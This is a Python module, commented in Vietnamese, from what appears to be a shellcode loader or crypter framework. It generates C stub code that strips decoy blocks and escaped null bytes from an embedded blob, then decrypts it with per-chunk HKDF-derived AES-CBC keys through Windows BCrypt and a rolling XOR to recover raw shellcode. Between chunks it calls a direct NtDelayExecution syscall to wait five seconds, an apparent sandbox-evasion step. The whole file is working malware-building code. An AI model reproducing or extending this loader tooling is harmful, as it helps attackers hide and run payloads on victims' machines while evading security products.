"""
Module 3 decode stub generator.

Sinh C code để reverse toàn bộ M2 pipeline:
    final_blob → remove_decoys → unescape_nulls → combined_aes
    → AES decrypt per chunk → xor_output → XOR decrypt → raw shellcode
"""

from __future__ import annotations

import base64
from dataclasses import dataclass
from typing import Optional

from src.common.exceptions import FrameworkError
from src.common.ir import IRObject
from src.common.logger import get_m3_logger
from src.m3_loader.builder import c_bytes_array, c_uint_array


_log = get_m3_logger()


# ══════════════════════════════════════════════════════════════════════════
# CONSTANTS — MUST MATCH M2 module
# ══════════════════════════════════════════════════════════════════════════

from src.m2_transform.entropy import (
    DECOY_BLOCK_ENTROPY,
    DECOY_BLOCK_BYTES,
    DECOY_BLOCK_SIZE,
    DECOY_MAGIC,
    DECOY_PATTERN,
)

from src.m2_transform.nullbyte import (
    MARKER_NULL,
    MARKER_SELF,
)

# ══════════════════════════════════════════════════════════════════════════
# DECODED DATA RESULT — Python-side reference
# ══════════════════════════════════════════════════════════════════════════

@dataclass
class DecodedData:
    """
    Kết quả decode reference — tính bởi Python, dùng để verify C code.

    Attributes:
        master_key:      32 bytes master key.
        xor_key:         16 bytes XOR key.
        final_blob:      Toàn bộ data sau interleave decoy (base64 decoded).
        ivs:             List IVs của từng chunk.
        chunk_sizes:     Size của raw chunks (pre-AES).
        encrypted_sizes: Size của AES chunks (post-AES).
        chunk_offsets:   Offset của từng chunk trong XOR output.
        escape_byte:     ESC byte hoặc None nếu không escape.
        decoy_count:     Số decoy block đã chèn.
        combined_aes:    Data sau remove_decoy + unescape (= AES ciphertexts ghép lại).
    """

    master_key: bytes
    xor_key: bytes
    final_blob: bytes
    ivs: list[bytes]
    chunk_sizes: list[int]
    encrypted_sizes: list[int]
    chunk_offsets: list[int]
    escape_byte: Optional[int]
    decoy_count: int
    combined_aes: bytes
    xor_output: bytes = b""
    raw_shelllcode: bytes = b""

    @property
    def chunk_count(self) -> int:
        return len(self.ivs)

    @property
    def has_escape(self) -> bool:
        return self.escape_byte is not None


# ══════════════════════════════════════════════════════════════════════════
# EXTRACT DATA FROM IR (Python reference)
# ══════════════════════════════════════════════════════════════════════════

def extract_decoded_data(ir: IRObject) -> DecodedData:
    """
    Extract toàn bộ data cần cho decode từ IR.

    Tính toán Python-side reference (combined_aes) để verify C code sau này.

    Args:
        ir: IRObject đã qua M2 (validate stage="m2").

    Returns:
        DecodedData với đầy đủ field.

    Raises:
        FrameworkError: IR thiếu field bắt buộc.
    """
    ir.validate(stage="m2")

    # Extract từ IR
    master_key = bytes.fromhex(ir.key_material["master_key_hex"])
    xor_key = bytes.fromhex(ir.key_material["xor_key_hex"])

    final_blob_b64 = ir.payload.get("final_blob_b64")
    if final_blob_b64 is None:
        raise FrameworkError(
            "IR missing payload.final_blob_b64 — was M2 pipeline used?",
        )
    final_blob = base64.b64decode(final_blob_b64)

    ivs_b64 = ir.payload.get("ivs_b64", [])
    ivs = [base64.b64decode(x) for x in ivs_b64]

    chunk_sizes = ir.payload.get("chunk_sizes", [])
    encrypted_sizes = ir.payload.get("encrypted_sizes", [])
    chunk_offsets = ir.payload.get("chunk_offsets", [])
    escape_byte = ir.payload.get("escape_byte")  # int hoặc None
    decoy_count = ir.payload.get("decoy_count", 0)

    # Compute combined_aes = remove_decoys + unescape (Python reference)
    combined_aes = _compute_combined_aes(
        final_blob, escape_byte, decoy_count
    )

    xor_output = _compute_xor_output(
        combined_aes, master_key, ivs,
        chunk_sizes, encrypted_sizes, chunk_offsets,
    )

    return DecodedData(
        master_key=master_key,
        xor_key=xor_key,
        final_blob=final_blob,
        ivs=ivs,
        chunk_sizes=chunk_sizes,
        encrypted_sizes=encrypted_sizes,
        chunk_offsets=chunk_offsets,
        escape_byte=escape_byte,
        decoy_count=decoy_count,
        combined_aes=combined_aes,
        xor_output=xor_output,
    )


def _compute_combined_aes(
    final_blob: bytes,
    escape_byte: Optional[int],
    decoy_count: int,
) -> bytes:
    """
    Python-side reference: tính combined_aes từ final_blob.

    Flow: remove decoys → unescape nulls
    """
    # Step 1: Remove decoys
    stream = _remove_decoys(final_blob)

    # Step 2: Unescape nếu có
    if escape_byte is not None and escape_byte > 0:
        stream = _unescape_nulls(stream, escape_byte)

    return stream

def _compute_xor_output(
    combined_aes: bytes,
    master_key: bytes,
    ivs: list[bytes],
    chunk_sizes: list[int],
    encrypted_sizes: list[int],
    chunk_offsets: list[int],
) -> bytes:
    """
    Python reference: compute XOR output từ combined_aes + metadata.

    Flow: split combined_aes → decrypt từng chunk → concat = xor_output.
    """
    from src.m2_transform.chunking import EncryptedChunk, decrypt_chunks

    chunks = []
    offset = 0
    for i, iv in enumerate(ivs):
        chunk_data = combined_aes[offset : offset + encrypted_sizes[i]]
        chunks.append(
            EncryptedChunk(
                data=chunk_data,
                iv=iv,
                index=i,
                offset=chunk_offsets[i],
                original_size=chunk_sizes[i],
            )
        )
        offset += encrypted_sizes[i]

    return decrypt_chunks(chunks, master_key)

def _remove_decoys(data: bytes) -> bytes:
    """Python reference — giống entropy.remove_decoys."""
    result = bytearray()
    i = 0
    n = len(data)
    while i < n:
        if i + DECOY_BLOCK_SIZE <= n:
            if data[i : i + DECOY_BLOCK_SIZE] == DECOY_BLOCK_BYTES:
                i += DECOY_BLOCK_SIZE
                continue
        result.append(data[i])
        i += 1
    return bytes(result)


def _unescape_nulls(data: bytes, escape_byte: int) -> bytes:
    """Python reference — giống nullbyte.null_byte_unescape."""
    result = bytearray()
    i = 0
    n = len(data)
    while i < n:
        byte = data[i]
        if byte == escape_byte:
            if i + 1 >= n:
                raise FrameworkError("Trailing escape byte")
            marker = data[i + 1]
            if marker == MARKER_NULL:
                result.append(0x00)
                i += 2
            elif marker == MARKER_SELF:
                result.append(escape_byte)
                i += 2
            else:
                raise FrameworkError(f"Invalid marker 0x{marker:02X}")
        else:
            result.append(byte)
            i += 1
    return bytes(result)


# ══════════════════════════════════════════════════════════════════════════
# C DECLARATIONS GENERATOR
# ══════════════════════════════════════════════════════════════════════════

def generate_data_declarations(decoded: DecodedData) -> str:
    """
    Sinh C code khai báo toàn bộ data cần cho decode.

    Args:
        decoded: DecodedData từ extract_decoded_data().

    Returns:
        C source code string (không có function, chỉ declarations).
    """
    parts: list[str] = []

    # Master key
    parts.append(c_bytes_array(decoded.master_key, "g_master_key"))
    parts.append(
        f"static const unsigned int g_master_key_len = {len(decoded.master_key)};"
    )

    # XOR key
    parts.append(c_bytes_array(decoded.xor_key, "g_xor_key"))
    parts.append(
        f"static const unsigned int g_xor_key_len = {len(decoded.xor_key)};"
    )

    # Final blob
    parts.append(c_bytes_array(decoded.final_blob, "g_final_blob"))
    parts.append(
        f"static const unsigned int g_final_blob_len = "
        f"{len(decoded.final_blob)};"
    )

    # IVs
    parts.append(_generate_ivs_decl(decoded.ivs))
    parts.append(
        f"static const unsigned int g_chunk_count = {len(decoded.ivs)};"
    )

    # Chunk sizes + offsets
    parts.append(c_uint_array(decoded.chunk_sizes, "g_chunk_sizes"))
    parts.append(
        c_uint_array(decoded.encrypted_sizes, "g_encrypted_sizes")
    )
    parts.append(c_uint_array(decoded.chunk_offsets, "g_chunk_offsets"))

    # Escape
    parts.append(
        f"static const int g_has_escape = "
        f"{1 if decoded.has_escape else 0};"
    )
    parts.append(
        f"static const unsigned int g_escape_byte = "
        f"{decoded.escape_byte if decoded.escape_byte is not None else 0};"
    )

    # Decoy count
    parts.append(
        f"static const unsigned int g_decoy_count = {decoded.decoy_count};"
    )

    # Decoy pattern (dùng để remove_decoys)
    parts.append(
        c_bytes_array(DECOY_BLOCK_BYTES, "g_decoy_pattern")
    )
    parts.append(
        f"static const unsigned int g_decoy_pattern_len = "
        f"{len(DECOY_BLOCK_BYTES)};"
    )

    # Markers
    parts.append(f"static const unsigned int g_marker_null = {MARKER_NULL};")
    parts.append(f"static const unsigned int g_marker_self = {MARKER_SELF};")

    return "\n".join(parts)


def _generate_ivs_decl(ivs: list[bytes]) -> str:
    """Sinh C array 2 chiều cho danh sách IVs."""
    if not ivs:
        return "static const unsigned char g_ivs[1][16] = { { 0 } };"

    lines = ["static const unsigned char g_ivs[][16] = {"]
    for iv in ivs:
        hex_values = ", ".join(f"0x{b:02X}" for b in iv)
        lines.append(f"    {{ {hex_values} }},")
    lines.append("};")
    return "\n".join(lines)


# ══════════════════════════════════════════════════════════════════════════
# C STUB GENERATORS — Decode primitives
# ══════════════════════════════════════════════════════════════════════════

def generate_decode_stub_basic() -> str:
    """
    Stub C code Phase 3B.1+3B.2: remove_decoys + unescape_nulls.

    Không cần external lib — chỉ dùng string.h (memcmp, memcpy).

    Returns:
        C function definitions (không có main).
    """
    return """
// ═══════════════════════════════════════════════════════════════════════
// Phase 3B.1+3B.2: Basic decode primitives
// ═══════════════════════════════════════════════════════════════════════

/**
 * Remove decoy blocks (16-byte pattern) từ stream.
 * Giống hệt entropy.remove_decoys() bên Python.
 */
int remove_decoys(
    const unsigned char* input,
    unsigned int input_len,
    unsigned char* output,
    unsigned int* output_len
) {
    unsigned int i = 0;
    unsigned int j = 0;

    while (i < input_len) {
        if (i + g_decoy_pattern_len <= input_len &&
            memcmp(&input[i], g_decoy_pattern, g_decoy_pattern_len) == 0) {
            i += g_decoy_pattern_len;
        } else {
            output[j++] = input[i++];
        }
    }

    *output_len = j;
    return 0;
}

/**
 * Unescape null bytes (reverse của nullbyte.escape_nulls).
 * Giống hệt nullbyte.null_byte_unescape() bên Python.
 */
int unescape_nulls(
    const unsigned char* input,
    unsigned int input_len,
    unsigned int escape_byte,
    unsigned char* output,
    unsigned int* output_len
) {
    unsigned int i = 0;
    unsigned int j = 0;

    while (i < input_len) {
        if (input[i] == escape_byte && i + 1 < input_len) {
            unsigned char marker = input[i + 1];
            if (marker == g_marker_null) {
                output[j++] = 0x00;
                i += 2;
            } else if (marker == g_marker_self) {
                output[j++] = (unsigned char)escape_byte;
                i += 2;
            } else {
                // Unknown marker — copy nguyên
                output[j++] = input[i++];
            }
        } else {
            output[j++] = input[i++];
        }
    }

    *output_len = j;
    return 0;
}

/**
 * Decode Phase 3B.2: final_blob → combined_aes.
 * Remove decoys + unescape nulls.
 */
int decode_to_combined_aes(
    unsigned char* output,
    unsigned int* output_len
) {
    unsigned char temp[65536];
    unsigned int temp_len = 0;
    unsigned int combined_len = 0;

    // [1] Remove decoys
    remove_decoys(g_final_blob, g_final_blob_len, temp, &temp_len);

    // [2] Unescape nếu cần
    if (g_has_escape) {
        unescape_nulls(
            temp, temp_len, g_escape_byte,
            output, &combined_len
        );
    } else {
        memcpy(output, temp, temp_len);
        combined_len = temp_len;
    }

    *output_len = combined_len;
    return 0;
}
"""


# ══════════════════════════════════════════════════════════════════════════
# C MAIN BODY GENERATORS — cho từng phase test
# ══════════════════════════════════════════════════════════════════════════

def generate_main_body_b1() -> str:
    """Main body Phase 3B.1: verify data load bằng cách in metadata."""
    return """
int main(void) {
    printf("chunk_count=%u\\n", g_chunk_count);
    printf("has_escape=%d\\n", g_has_escape);
    printf("escape_byte=%u\\n", g_escape_byte);
    printf("decoy_count=%u\\n", g_decoy_count);
    printf("final_blob_len=%u\\n", g_final_blob_len);
    printf("master_key_len=%u\\n", g_master_key_len);
    printf("xor_key_len=%u\\n", g_xor_key_len);

    // In chunk_sizes
    printf("chunk_sizes=");
    for (unsigned int i = 0; i < g_chunk_count; i++) {
        printf("%u", g_chunk_sizes[i]);
        if (i < g_chunk_count - 1) printf(",");
    }
    printf("\\n");

    // In encrypted_sizes
    printf("encrypted_sizes=");
    for (unsigned int i = 0; i < g_chunk_count; i++) {
        printf("%u", g_encrypted_sizes[i]);
        if (i < g_chunk_count - 1) printf(",");
    }
    printf("\\n");

    return 0;
}
"""


def generate_main_body_b2(output_path: str = "combined_aes.bin") -> str:
    """Main body Phase 3B.2: decode → combined_aes → ghi file."""
    return f"""
int main(void) {{
    unsigned char output[65536];
    unsigned int output_len = 0;

    int rc = decode_to_combined_aes(output, &output_len);
    if (rc != 0) {{
        printf("ERROR: decode failed\\n");
        return 1;
    }}

    // Ghi ra file để Python verify
    FILE* f = fopen("{output_path}", "wb");
    if (!f) {{
        printf("ERROR: cannot open output file\\n");
        return 1;
    }}
    fwrite(output, 1, output_len, f);
    fclose(f);

    printf("combined_aes_len=%u\\n", output_len);
    return 0;
}}
"""


def generate_crypto_stub() -> str:
    return r"""
// ═══════════════════════════════════════════════════════════════════════
// Phase 3B.3: AES-CBC decrypt + HKDF (BCrypt-based) - Fixed
// ═══════════════════════════════════════════════════════════════════════
#include <bcrypt.h>

int hmac_sha256(
    const unsigned char* key, unsigned int key_len,
    const unsigned char* data, unsigned int data_len,
    unsigned char* output, unsigned int* output_len
) {
    BCRYPT_ALG_HANDLE  hAlg  = NULL;
    BCRYPT_HASH_HANDLE hHash = NULL;
    unsigned char hash_obj[1024];
    DWORD hash_obj_len = 0, cb_result = 0;
    NTSTATUS status;
    int ret = -1;

    status = BCryptOpenAlgorithmProvider(
        &hAlg, BCRYPT_SHA256_ALGORITHM, NULL, BCRYPT_ALG_HANDLE_HMAC_FLAG);
    if (!BCRYPT_SUCCESS(status)) {
        printf("[-] BCryptOpenAlgorithmProvider (HMAC) failed: 0x%08X\n", status);
        goto cleanup;
    }

    status = BCryptGetProperty(
        hAlg, BCRYPT_OBJECT_LENGTH,
        (PUCHAR)&hash_obj_len, sizeof(hash_obj_len), &cb_result, 0);
    if (!BCRYPT_SUCCESS(status) || hash_obj_len > sizeof(hash_obj)) {
        printf("[-] BCryptGetProperty (HMAC) failed or buffer too small\n");
        goto cleanup;
    }

    status = BCryptCreateHash(
        hAlg, &hHash, hash_obj, hash_obj_len,
        (PUCHAR)key, key_len, 0);
    if (!BCRYPT_SUCCESS(status)) {
        printf("[-] BCryptCreateHash failed: 0x%08X\n", status);
        goto cleanup;
    }

    status = BCryptHashData(hHash, (PUCHAR)data, data_len, 0);
    if (!BCRYPT_SUCCESS(status)) {
        printf("[-] BCryptHashData failed: 0x%08X\n", status);
        goto cleanup;
    }

    status = BCryptFinishHash(hHash, output, 32, 0);
    if (!BCRYPT_SUCCESS(status)) {
        printf("[-] BCryptFinishHash failed: 0x%08X\n", status);
        goto cleanup;
    }

    *output_len = 32;
    ret = 0;

cleanup:
    if (hHash) BCryptDestroyHash(hHash);
    if (hAlg)  BCryptCloseAlgorithmProvider(hAlg, 0);
    return ret;
}

int hkdf_sha256(
    const unsigned char* ikm, unsigned int ikm_len,
    const unsigned char* salt, unsigned int salt_len,
    const unsigned char* info, unsigned int info_len,
    unsigned char* output, unsigned int output_len
) {
    unsigned char prk[32];
    unsigned char t1_input[512];
    unsigned char t1[32];
    unsigned int tmp_len = 0;
    int ret;

    if (output_len > 32) return -1;
    if (info_len + 1 > sizeof(t1_input)) return -1;

    ret = hmac_sha256(salt, salt_len, ikm, ikm_len, prk, &tmp_len);
    if (ret != 0) return ret;

    memcpy(t1_input, info, info_len);
    t1_input[info_len] = 0x01;

    ret = hmac_sha256(prk, 32, t1_input, info_len + 1, t1, &tmp_len);
    if (ret != 0) return ret;

    memcpy(output, t1, output_len);
    return 0;
}

int aes_cbc_decrypt(
    const unsigned char* ciphertext, unsigned int ct_len,
    const unsigned char* key, unsigned int key_len,
    const unsigned char* iv, unsigned int iv_len,
    unsigned char* output, unsigned int* output_len
) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    unsigned char key_obj[1024];
    unsigned char iv_copy[16];
    DWORD key_obj_len = 0, cb_result = 0, bytes_done = 0;
    NTSTATUS status;
    int ret = -1;

    if (iv_len != 16) return -1;
    memcpy(iv_copy, iv, 16);

    status = BCryptOpenAlgorithmProvider(
        &hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (!BCRYPT_SUCCESS(status)) {
        printf("[-] BCryptOpenAlgorithmProvider (AES) failed: 0x%08X\n", status);
        goto cleanup;
    }

    status = BCryptSetProperty(
        hAlg, BCRYPT_CHAINING_MODE,
        (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
        sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    if (!BCRYPT_SUCCESS(status)) {
        printf("[-] BCryptSetProperty (CBC) failed: 0x%08X\n", status);
        goto cleanup;
    }

    status = BCryptGetProperty(
        hAlg, BCRYPT_OBJECT_LENGTH,
        (PUCHAR)&key_obj_len, sizeof(key_obj_len), &cb_result, 0);
    if (!BCRYPT_SUCCESS(status) || key_obj_len > sizeof(key_obj)) {
        printf("[-] BCryptGetProperty (AES) failed or buffer too small (need %lu)\n", key_obj_len);
        goto cleanup;
    }

    status = BCryptGenerateSymmetricKey(
        hAlg, &hKey, key_obj, key_obj_len,
        (PUCHAR)key, key_len, 0);
    if (!BCRYPT_SUCCESS(status)) {
        printf("[-] BCryptGenerateSymmetricKey failed: 0x%08X\n", status);
        goto cleanup;
    }

    status = BCryptDecrypt(
        hKey, (PUCHAR)ciphertext, ct_len, NULL,
        iv_copy, 16, output, ct_len, &bytes_done,
        BCRYPT_BLOCK_PADDING);
    
    if (!BCRYPT_SUCCESS(status)) {
        printf("[-] BCryptDecrypt failed: 0x%08X (có thể do sai Key hoặc Padding)\n", status);
        goto cleanup;
    }

    *output_len = bytes_done;
    ret = 0;

cleanup:
    if (hKey) BCryptDestroyKey(hKey);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    return ret;
}

// ═══════════════════════════════════════════════════════════════════════
// Decode Orchestrator
// ═══════════════════════════════════════════════════════════════════════

int decode_chunks(
    unsigned char* output,
    unsigned int* output_len
) {
    unsigned char combined[65536];
    unsigned int combined_len = 0;
    unsigned char chunk_key[32];
    unsigned char chunk_plain[65536];
    unsigned int chunk_plain_len = 0;
    unsigned char info[64];
    int info_len;
    int rc;

    // [1] Get combined_aes (Phase 3B.2)
    rc = decode_to_combined_aes(combined, &combined_len);
    if (rc != 0) {
        printf("ERROR: decode_to_combined_aes failed (rc=%d)\n", rc);
        return rc;
    }

    // Verify combined_len khớp với sum(encrypted_sizes)
    unsigned int expected_combined = 0;
    for (unsigned int i = 0; i < g_chunk_count; i++)
        expected_combined += g_encrypted_sizes[i];
    if (combined_len != expected_combined) {
        printf("ERROR: combined_aes_len=%u, expected %u\n",
               combined_len, expected_combined);
        return -1;
    }

    // [2] Decrypt từng chunk
    unsigned int chunk_offset_in_combined = 0;
    unsigned int out_offset = 0;

    for (unsigned int i = 0; i < g_chunk_count; i++) {
        // Derive per-chunk key: HKDF(master, salt=iv[i], info="chunk-key-i")
        info_len = snprintf(
            (char*)info, sizeof(info), "chunk-key-%u", i);
        if (info_len < 0 || info_len >= (int)sizeof(info)) {
            printf("ERROR: info buffer too small\n");
            return -1;
        }

        rc = hkdf_sha256(
            g_master_key, g_master_key_len,
            g_ivs[i], 16,
            info, (unsigned int)info_len,
            chunk_key, 32);
        if (rc != 0) {
            printf("ERROR: HKDF failed at chunk %u\n", i);
            return rc;
        }

        // AES-CBC decrypt chunk
        rc = aes_cbc_decrypt(
            combined + chunk_offset_in_combined, g_encrypted_sizes[i],
            chunk_key, 32,
            g_ivs[i], 16,
            chunk_plain, &chunk_plain_len);
        if (rc != 0) {
            printf("ERROR: AES decrypt failed at chunk %u\n", i);
            return rc;
        }

        // Verify size khớp g_chunk_sizes[i]
        if (chunk_plain_len != g_chunk_sizes[i]) {
            printf("ERROR: chunk %u size mismatch: got %u, expected %u\n",
                   i, chunk_plain_len, g_chunk_sizes[i]);
            return -1;
        }

        // Copy vào đúng vị trí trong XOR output
        memcpy(output + g_chunk_offsets[i], chunk_plain, chunk_plain_len);

        chunk_offset_in_combined += g_encrypted_sizes[i];
        out_offset += chunk_plain_len;

        if (i < g_chunk_count - 1) {
            LARGE_INTEGER delay;
            // Delay 5000ms = 5 giây (âm vì là relative time)
            delay.QuadPart = -(LONGLONG)5000 * 10000LL; 
            sys_NtDelayExecution(FALSE, &delay);
        }

    }

    *output_len = out_offset;
    return 0;
}
"""


def generate_main_body_b3(output_path: str = "xor_output.bin") -> str:
    """Main body Phase 3B.3: decode chunks → ghi xor_output."""
    return f"""
int main(void) {{
    unsigned char output[65536];
    unsigned int output_len = 0;

    int rc = decode_chunks(output, &output_len);
    if (rc != 0) {{
        printf("ERROR: decode_chunks failed (rc=%d)\\n", rc);
        return 1;
    }}

    FILE* f = fopen("{output_path}", "wb");
    if (!f) {{
        printf("ERROR: cannot open output file\\n");
        return 1;
    }}
    fwrite(output, 1, output_len, f);
    fclose(f);

    printf("xor_output_len=%u\\n", output_len);
    return 0;
}}
"""

def generate_xor_decrypt_stub() -> str:
    """Sinh C code giải mã XOR Rolling (bước cuối cùng của M2)."""
    return r"""
void xor_rolling_decrypt(unsigned char* data, unsigned int len, const unsigned char* key, unsigned int key_len) {
    unsigned char prev_cipher = key[0];
    for (unsigned int i = 0; i < len; i++) {
        unsigned char key_byte = key[i % key_len];
        
        // Ép kiểu chính xác như Python để tránh lỗi tràn số
        unsigned int idx = (unsigned int)i;
        unsigned int mix = (idx & 0xFF) ^ ((idx >> 8) & 0xFF) ^ ((idx >> 16) & 0xFF) ^ ((idx >> 24) & 0xFF);
        
        unsigned char effective_key = key_byte ^ prev_cipher ^ (unsigned char)mix;
        unsigned char c = data[i];
        data[i] = c ^ effective_key;
        prev_cipher = c;
    }
}
"""

__all__ = [
    "DECOY_BLOCK_SIZE",
    "DECOY_MAGIC",
    "DECOY_PATTERN",
    "MARKER_NULL",
    "MARKER_SELF",
    "DecodedData",
    "extract_decoded_data",
    "generate_data_declarations",
    "generate_decode_stub_basic",
    "generate_main_body_b1",
    "generate_main_body_b2",
    "generate_full_source",
    "generate_crypto_stub",
    "generate_main_body_b3",
]